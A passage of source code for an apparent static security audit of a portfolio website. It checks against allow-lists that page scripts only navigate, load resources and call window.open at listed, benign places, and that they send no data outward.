  'src/app/components/article/parts.tsx | <img> srcset | block | b.srcset',
  'src/app/contact/Contact.tsx | <a> href | links().map() | link.url',
  'src/app/contact/region.tsx | <Dynamic> | ContactRegion | {links()}',
  'src/app/main.tsx | <Dynamic> | render() | {addresses()}',
  'src/app/reader/Reader.tsx | <Dynamic> | Reader | {n().ui.NoteRegion}',
  'src/app/reader/Reader.tsx | <a> href | Reader | "/portfolio/"',
  "src/app/reader/Reader.tsx | <a> href | Reader | '/portfolio/#' + projectListAnchor",
  'src/app/reader/Reader.tsx | <a> href | Reader | `#${h.id}`',
  'src/app/reader/Reader.tsx | <a> href | Reader | demo().url',
  'src/app/reader/region.tsx | <Dynamic> | ReaderRegion | {frame()}',
];
const FETCHES=['src/app/reader/views.ts | path.slice(1) + VIEW_FILE',"src/content/load.js | '/content.json'",'src/content/load.js | url',"src/content/portfolio.ts | '/pages.json'",'src/engine/room/machines.ts | url','src/engine/room/model.ts | '+'\u0060$'+'{base}/scene.json\u0060','src/engine/room/skeleton.ts | url','src/engine/room/textures.ts | url','src/engine/room/warm.ts | '+'\u0060$'+'{base}/scene.json\u0060',"src/flight/assembly.ts | '/flight/' + file + '.arc'",'src/glb.ts | url','src/glb.ts | url',"src/pages/blueprint.js | r.glb.replace('room.glb', 'scene.json')"];
export function agtExits(source){
  const t=new Theory('agt-exits','The own scripts of the pages leave a page, load and send only at listed places, and their one call of window.open follows a tap on the picture');
  const scripts=['index.html','station/index.html','public/404.html'].flatMap(path=>[...source.read(path).matchAll(/<script(?![^>]*\ssrc=)[^>]*>([\s\S]*?)<\/script>/g)].map(([,code])=>[path,code,parse(path+'.ts',code)]));
  const rows=[...programFiles(source).filter(([path])=>!path.startsWith('src/pages/site/')),...scripts],found=rows.flatMap(([path,,file])=>exitsOf(path,file)),fetches=found.filter(e=>e.what==='fetch'),others=found.filter(e=>e.what!=='fetch');
  const plain=xs=>xs.map(x=>x.join(' | ')).sort(),sorted=xs=>[...xs].sort(),row=e=>[e.path,e.what,e.holder,e.address.includes('OPEN</a>')?'room card':e.address],hit=code=>exitsOf('sample',parse('sample.tsx',code)).length>0;
  const missed=LEAVING.filter(c=>!hit(c)),false_=STAYING.filter(hit);
  t.prove('The search finds every sample of a way out, also under another name, and passes over every harmless sample',bool(LEAVING.length>50&&!missed.length&&!false_.length));
  t.prove('The code of the pages leaves a page, copies text, passes on a whole browser object or picks a window property by a variable only at the listed places, with the listed addresses',bool(scripts.length===1&&same(plain(others.filter(e=>!e.writes).map(row)),sorted(WAYS_OUT))));
  const template=e=>e.what.startsWith('<');
  t.prove('The code gives an address or markup to an element only at the listed places, with the listed values',bool(same(plain(others.filter(e=>e.writes&&!template(e)).map(row)),sorted(WRITES))));
  t.prove('The templates give an address to a link or a picture only at the listed places, and they have no form and no frame',bool(TEMPLATES.length>30&&same(plain(others.filter(template).map(row)),sorted(TEMPLATES))));
  const packed=rows.flatMap(([,,file])=>all(file,n=>ts.isCallExpression(n)&&n.expression.getText()==='unpackGLB'));
  t.prove('Every request of the code goes to a listed address and only reads: none has a method or a body, and the code makes no form, beacon, socket, worker or frame',
    bool(same(plain(fetches.map(e=>[e.path,e.address])),sorted(FETCHES))&&fetches.every(e=>sending(e.args)==='plain'||e.path==='src/glb.ts'&&e.holder==='unpackGLB'&&sending(e.args)==='given options')&&packed.length>0&&packed.every(n=>sending(n.arguments)==='plain')));
  const used=name=>plain(uses(rows,name).filter(u=>u[2]!=='definition').map(u=>[u[0],u[1],u[3]])),boot=source.tree(BOOT),own=all(boot,n=>ts.isPropertyAssignment(n)&&n.name.getText()==='onLink')[0]?.initializer;
  t.prove('The one call of window.open belongs to the station, which makes it only after a tap on the picture, and only the pointer on the picture taps',
    bool(!!own&&all(own,n=>ts.isCallExpression(n)&&n.expression.getText()==='window.open').length===1&&same(used('onLink'),plain([['src/app/shell/boot.ts','boot','onLink'],['src/app/shell/boot.ts','onLink','onLink'],['src/engine/station.ts','tap','host.onLink']]))&&
      same(used('tap').filter(x=>!x.includes('| can.')),plain([['src/app/shell/input.ts','onTap()','station.tap'],['src/tap.ts','element.addEventListener()','tap']]))));
  const door=all(boot,n=>ts.isCallExpression(n)&&n.expression.getText()==='location.assign')[0];
  t.prove('The one other jump of the station page goes to a path that the doors of the site give',bool(!!door&&same(used('connectDoors'),['src/app/shell/boot.ts | boot | connectDoors'])));
  t.prove('The page starts the bridge at one place, and no other file reads the agent',bool(same(used('agentLater'),['src/app/main.tsx | later | agentLater'])&&!uses(rows,'stationAgent').length));
  source.record('Ways out of the station page',[own,door].filter(Boolean));
  t.facts={files:rows.length,samples:[LEAVING.length,STAYING.length],missed,false_,waysOut:plain(others.filter(e=>!e.writes).map(row)),writes:others.filter(e=>e.writes).length,requests:fetches.length};
  return t;
}
export const agentRules=source=>[...agtPolicy(source),agtMarks(source),agtPages(source),agtLater(source),agtStation(source),agtClose(source),agtConnect(source),agtChain(source),agtReach(source),agtExits(source)];
